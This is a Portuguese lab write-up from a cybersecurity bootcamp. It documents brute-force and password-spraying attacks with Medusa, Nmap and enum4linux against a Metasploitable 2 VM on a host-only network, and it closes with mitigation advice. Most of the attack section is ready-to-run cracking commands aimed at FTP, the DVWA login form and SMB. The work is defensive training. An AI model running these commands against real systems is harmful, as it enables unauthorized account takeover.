# Simulação de Ataque de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da DIO (Bootcamp Santander Cibersegurança), com o objetivo de simular ataques controlados de força bruta e *password spraying* em ambiente isolado e documentar medidas de prevenção e mitigação.

> **Aviso:** Todos os testes foram realizados exclusivamente em ambiente de laboratório controlado e isolado (VirtualBox Host-Only), para fins educacionais.

---

## 1. Ambiente e Topologia

- **Atacante:** Kali Linux (VirtualBox - Rede Host-Only)
- **Alvo:** Metasploitable 2 (`192.168.56.102` - Rede Host-Only)
- **Ferramentas utilizadas:** `Medusa`, `Nmap`, `Enum4linux`, `FTP`, `smbclient` e `DVWA`.

### Identificação do alvo e varredura de serviços
![IP do Metasploitable 2](images/01-ip-metasploitable2.jpg)

Varredura com Nmap nas portas `21` (FTP), `80` (HTTP/DVWA), `139` e `445` (SMB):
```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```
![Varredura Nmap](images/04-nmap-servicos.jpg)

---

## 2. Preparação das Wordlists

Foram criadas listas simples de usuários e senhas para validação dos ataques em laboratório (`wordlists/users.txt` e `wordlists/passwords.txt`).

![Criação das Wordlists](images/02-criacao-wordlists.jpg)
![Conteúdo das Wordlists](images/03-conteudo-wordlists.jpg)

---

## 3. Cenários Executados

### Cenário 1: Força Bruta em FTP (Porta 21)
Comando executado com Medusa:
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```
O Medusa identificou credenciais válidas (`msfadmin:msfadmin` e `service:service`):

![Medusa FTP msfadmin](images/05-medusa-ftp-msfadmin.jpg)
![Medusa FTP service](images/06-medusa-ftp-service.jpg)

Validação de acesso via cliente FTP:
```bash
ftp 192.168.56.102
```
![Validação FTP](images/07-validacao-ftp.jpg)

---

### Cenário 2: Automação em Formulário Web (DVWA)
Com o DVWA configurado no nível de segurança **Low** e utilizando o cookie `PHPSESSID` da sessão autenticada, foi executado o módulo `web-form` do Medusa contra `http://192.168.56.102/dvwa/vulnerabilities/brute/`:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/?username=USER&password=PASS&Login=Login" \
  -m FORM_DATA:"get" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<SEU_PHPSESSID>; security=low"
```
![Medusa DVWA](images/08-medusa-dvwa.jpg)

---

### Cenário 3: Enumeração de Usuários e Password Spraying em SMB
Primeiro, foi realizada a enumeração de usuários via SMB com `enum4linux`:
```bash
enum4linux -U 192.168.56.102
```
![Enumeração SMB](images/09-enum4linux-smb.jpg)

Com a lista de usuários salvos em `wordlists/smb_users.txt`, foi executado o *password spraying* testando uma única senha comum (`-p msfadmin`) contra todos os usuários:
```bash
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p msfadmin -M smbnt -t 4
```
![SMB Wordlist e Spraying](images/10-smb-wordlist-e-spraying.jpg)

Validação listando os compartilhamentos SMB:
```bash
smbclient -L //192.168.56.102 -U msfadmin
```
![Validação SMB](images/11-validacao-smb.jpg)

---

## 4. Medidas de Mitigação e Prevenção

- **Política de Senhas e MFA:** Exigir senhas longas e complexas, evitar credenciais padrão e habilitar Autenticação Multifator (MFA).
- **Bloqueio e Rate Limiting:** Implementar bloqueio temporário de conta após falhas consecutivas (*account lockout*), *rate limiting* e CAPTCHA em formulários web.
- **Hardening de Serviços:**
  - **FTP:** Substituir FTP em texto claro por **SFTP** ou **SCP**.
  - **SMB:** Desabilitar SMBv1, restringir as portas 139/445 por firewall e bloquear enumeração anônima.
- **Monitoramento:** Utilizar ferramentas como **Fail2ban** para banir IPs com múltiplas falhas de autenticação e monitorar logs em um SIEM/IDS.